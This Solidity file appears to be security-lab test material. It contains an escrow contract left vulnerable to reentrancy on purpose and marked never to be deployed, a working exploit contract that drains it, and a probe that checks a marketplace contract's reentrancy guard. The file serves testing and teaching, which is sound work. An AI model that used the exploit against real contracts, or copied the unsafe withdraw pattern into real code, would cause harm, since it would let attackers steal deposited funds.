// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// @dev Deliberately vulnerable training target. Never deploy this contract.
contract VulnerableEscrow {
    mapping(address => uint256) public deposits;

    function deposit() external payable {
        require(msg.value > 0, "empty deposit");
        deposits[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = deposits[msg.sender];
        require(amount > 0, "no deposit");
        (bool sent,) = payable(msg.sender).call{value: amount}("");
        require(sent, "transfer failed");
        // Vulnerability: the balance is cleared after calling an untrusted receiver.
        deposits[msg.sender] = 0;
    }
}

contract ReentrancyExploit {
    VulnerableEscrow public immutable target;
    uint256 private attackAmount;

    constructor(address payable targetAddress) {
        target = VulnerableEscrow(targetAddress);
    }

    function attack() external payable {
        require(msg.value > 0, "fund attack first");
        attackAmount = msg.value;
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    receive() external payable {
        if (address(target).balance >= attackAmount) target.withdraw();
    }
}

interface IMarketplaceForProbe {
    function registerSpectrum(uint256, uint64, uint32, string calldata) external;
    function listSpectrum(uint256, uint256, uint64, uint64, uint64) external returns (uint256);
    function releasePayment(uint256) external;
}

/// @dev Probe used to check the real marketplace contract's reentrancy guard.
contract MarketplaceReentrancyProbe {
    IMarketplaceForProbe public immutable target;
    uint256 public leaseToAttack;
    bool public reentryRejected;

    constructor(address targetAddress) {
        target = IMarketplaceForProbe(targetAddress);
    }

    function registerAndList(uint256 spectrumId, uint64 auctionEnd, uint64 availableFrom, uint64 availableTo) external {
        target.registerSpectrum(spectrumId, 3500, 20, "Security lab");
        target.listSpectrum(spectrumId, 1 ether, auctionEnd, availableFrom, availableTo);
    }

    function attackRelease(uint256 leaseId) external {
        leaseToAttack = leaseId;
        target.releasePayment(leaseId);
    }

    receive() external payable {
        (bool succeeded,) = address(target).call(
            abi.encodeWithSelector(IMarketplaceForProbe.releasePayment.selector, leaseToAttack)
        );
        reentryRejected = !succeeded;
    }
}
